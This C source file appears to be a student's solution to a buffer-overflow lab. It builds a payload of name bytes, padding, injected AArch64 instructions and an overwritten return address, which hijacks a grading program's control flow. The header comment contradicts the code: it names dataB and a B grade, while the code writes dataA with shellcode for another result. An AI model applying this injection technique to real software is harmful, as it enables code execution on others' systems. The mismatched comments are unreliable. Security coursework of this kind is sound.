/*--------------------------------------------------------------------*/
/* createdataB.c                                                      */
/* Produces a file called dataB with the student name, a nullbyte,    */
/* padding to overrun the stack, and the address of the instruction   */
/* in main to get a B, the latter of which will overwrite getName's   */
/* stored x30.                                                        */
/* Author: Lakshit Ahuja                                              */
/*--------------------------------------------------------------------*/

#include <stdio.h>
#include "miniassembler.h"


/* writes to file dataB. Returns 0 for success. */
int main() {
    FILE *psFile;
    size_t i, padding;
    unsigned long ulData;
    unsigned int uiData;
    char name[] = "Lakshit Ahuja";
    
    psFile = fopen("dataA", "w");

    /* Name initially written with null terminating character. */
    fprintf(psFile, name);

    padding = (48 - (sizeof(name) + 1)) % 4;
    for (i = 0; i < padding; i++)
        putc('\0', psFile);

    uiData = MiniAssembler_mov(1, 0x44);
    fwrite(&uiData, sizeof (unsigned int), 1, psFile);

    uiData = MiniAssembler_mov(0, 0x41);
    fwrite(&uiData, sizeof (unsigned int), 1, psFile);
    
    uiData = MiniAssembler_strb(1, 0);
    fwrite(&uiData, sizeof (unsigned int), 1, psFile);

    uiData = MiniAssembler_b(0x40089c, 0x420058 + sizeof(name) + padding
                                       + 3 * sizeof(unsigned int));
    fwrite(&uiData, sizeof (unsigned int), 1, psFile);

    for (i = 0; i < (48 - sizeof(name) - padding - 4 * sizeof(unsigned int)); i++)
        putc('\0', psFile);

    ulData = 0x420058 + sizeof(name) + padding;
    fwrite(&ulData, sizeof(unsigned long), 1, psFile);

    return 0;
}